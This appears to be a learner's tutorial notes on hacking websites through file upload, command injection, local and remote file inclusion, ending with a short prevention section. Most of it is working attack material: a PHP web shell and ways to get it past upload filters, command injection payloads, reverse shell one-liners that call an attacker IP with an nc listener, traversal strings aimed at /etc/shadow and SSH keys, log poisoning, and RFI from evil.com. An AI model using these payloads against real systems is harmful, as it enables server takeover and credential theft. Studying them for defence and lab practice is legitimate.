# Website Hacking - File Upload, Code Execution & File Inclusion Vulns

## Discovering & Exploiting File Upload Vulnerabilities To Hack Websites

### What is a file upload vulnerability?

When a website lets users upload files but doesn't properly validate them, I can upload a malicious file — like a PHP web shell — and execute it on the server.

### The basic attack

1. Find a file upload form (profile picture, document upload, etc.)
2. Upload a PHP web shell instead of a legitimate file
3. Find the URL where the uploaded file is stored
4. Access that URL to execute commands on the server

### Simple PHP web shell

```php
<?php system($_GET['cmd']); ?>
```

Save as `shell.php`. Upload it. Then access:

```
https://targetsite.com/uploads/shell.php?cmd=whoami
https://targetsite.com/uploads/shell.php?cmd=ls+-la
https://targetsite.com/uploads/shell.php?cmd=cat+/etc/passwd
```

### Bypassing upload filters

Sites often restrict file types. Common bypasses:

**Change file extension:**
```
shell.php → shell.php5, shell.phtml, shell.pHp (case variation)
```

**Double extension:**
```
shell.php.jpg
```
Some servers execute based on the first extension. Some mis-configured servers execute any file with PHP anywhere in the name.

**Change MIME type:**
The browser sends a `Content-Type` header with the upload. Intercept the request in Burp Suite and change `Content-Type: application/x-php` to `Content-Type: image/jpeg`. A weak validator checks only the MIME type, not the actual content.

**Magic bytes:**
Some validators check the file's magic bytes (the first few bytes that identify the file type). Add the GIF magic bytes at the top of the PHP shell:

```php
GIF89a;
<?php system($_GET['cmd']); ?>
```

Rename to `shell.gif.php` or `shell.php`. The validator sees GIF magic bytes and accepts it, but the server executes PHP.

---

## Discovering & Exploiting Code Execution Vulnerabilities To Hack Websites

### What is a code execution vulnerability?

Some web applications pass user input directly to system commands without sanitization. If I can inject shell commands into user input, the server executes them.

Example vulnerable PHP:
```php
<?php
$file = $_GET['filename'];
system("cat " . $file);
?>
```

If I pass `filename=passwd;whoami`, the server runs:
```bash
cat passwd;whoami
```

### Command injection characters

| Character | Effect |
|---|---|
| `;` | Run next command regardless of the first |
| `&&` | Run next command only if first succeeds |
| `\|\|` | Run next command only if first fails |
| `\|` | Pipe output of first to second |
| `` `cmd` `` | Execute cmd and substitute output (backtick subshell) |
| `$(cmd)` | Same as backtick — modern syntax |

### Example payloads

```
# In a URL parameter
?filename=test.txt;whoami
?filename=test.txt|id
?filename=test.txt%0awhoami   (%0a = newline)

# Getting a reverse shell
?filename=test.txt;bash+-c+'bash+-i+>%26+/dev/tcp/MY_IP/4444+0>%261'
```

### Getting a reverse shell from code execution

```bash
# On my Kali machine — start listener
nc -lvp 4444

# Payload to inject (URL encoded)
bash -c 'bash -i >& /dev/tcp/192.168.1.100/4444 0>&1'
```

---

## Discovering & Exploiting Local File Inclusion Vulnerabilities

### What is LFI?

Local File Inclusion happens when a web app includes files based on user input without proper validation. I can manipulate the path to include files from elsewhere on the server — including sensitive ones.

Vulnerable PHP:
```php
<?php
$page = $_GET['page'];
include($page . '.php');
?>
```

Normal use: `?page=about` → includes `about.php`

LFI attack: `?page=../../../../etc/passwd`

The `../` sequences traverse up the directory tree. On Linux, `/etc/passwd` lists all users on the system.

### Common LFI targets

```
/etc/passwd                    # user accounts
/etc/shadow                    # password hashes (usually requires root)
/etc/hosts                     # local DNS
/var/log/apache2/access.log    # Apache access logs
/var/log/auth.log              # authentication logs (SSH attempts, etc.)
/proc/self/environ             # environment variables (may contain credentials)
/home/user/.ssh/id_rsa         # SSH private key
```

### Path traversal bypasses

If the app strips `../`:

```
....//....//....//etc/passwd   (double-slash trick)
..%2F..%2F..%2Fetc%2Fpasswd   (URL encoding)
..%252F..%252Fetc%252Fpasswd   (double URL encoding)
```

### LFI to Remote Code Execution

If I can write to a log file and then include it, I can execute code:

1. Make a request with PHP code in the User-Agent header:
   ```
   User-Agent: <?php system($_GET['cmd']); ?>
   ```
2. The server logs this to the access log
3. Include the access log via LFI:
   ```
   ?page=../../../../var/log/apache2/access.log&cmd=whoami
   ```

The PHP code in the log gets executed. This is **log poisoning**.

---

## Remote File Inclusion Vulnerabilities - Configuring PHP Settings

### What is RFI?

Remote File Inclusion is like LFI but instead of including local files, the app fetches and includes a file from a remote URL.

```php
// Vulnerable code
include($_GET['page']);
// With RFI enabled, this would include a remote URL:
// ?page=http://evil.com/shell.php
```

### PHP configuration for RFI

RFI requires `allow_url_include = On` in PHP's configuration. This is off by default in PHP 5.2+ and modern PHP. To test/practice with it:

```bash
# Find php.ini
php --ini

# Edit it
sudo nano /etc/php/8.x/apache2/php.ini

# Enable RFI (lab only — never on a real server)
allow_url_include = On
allow_url_fopen = On

# Restart Apache
sudo systemctl restart apache2
```

---

## Remote File Inclusion Vulnerabilities - Discovery & Exploitation

### The attack

1. Set up an HTTP server serving a malicious PHP file:

```bash
# Create the web shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Serve it
python3 -m http.server 80
```

2. Include it via the vulnerable parameter:

```
https://targetsite.com/index.php?page=http://MY_IP/shell.php&cmd=whoami
```

The target server fetches `shell.php` from my machine and executes it.

### Getting a reverse shell via RFI

```php
<!-- shell.php hosted on my machine -->
<?php
exec("/bin/bash -c 'bash -i >& /dev/tcp/MY_IP/4444 0>&1'");
?>
```

```bash
# Listener
nc -lvp 4444

# Include the shell
# ?page=http://MY_IP/shell.php
```

---

## Preventing The Above Vulnerabilities

### File upload protection

- Whitelist allowed file types, don't blacklist
- Check file content (magic bytes), not just extension or MIME type
- Rename uploaded files to random names — don't preserve the original name/extension
- Store uploads outside the web root — they shouldn't be directly accessible via URL
- Use a dedicated file storage service (S3, etc.) that doesn't execute code

```php
// Good: whitelist + random rename
$allowed = ['image/jpeg', 'image/png', 'image/gif'];
if (!in_array($mime_type, $allowed)) { die('Invalid file'); }
$filename = bin2hex(random_bytes(16)) . '.jpg';
move_uploaded_file($_FILES['file']['tmp_name'], '/var/uploads/' . $filename);
```

### Code execution protection

- Never pass user input to `system()`, `exec()`, `shell_exec()`, `passthru()`, or backticks
- If OS commands are necessary, use absolute paths and escape arguments:

```php
$safe = escapeshellarg($user_input);
system("/usr/bin/sometool " . $safe);
```

### File inclusion protection

- Never build file paths from user input
- Use a whitelist of allowed pages:

```php
$allowed_pages = ['home', 'about', 'contact'];
if (!in_array($_GET['page'], $allowed_pages)) { die('Invalid page'); }
include($_GET['page'] . '.php');
```

- Disable `allow_url_include` and `allow_url_fopen` in `php.ini`

---


_@kayShahbaaz (kayn0x)_
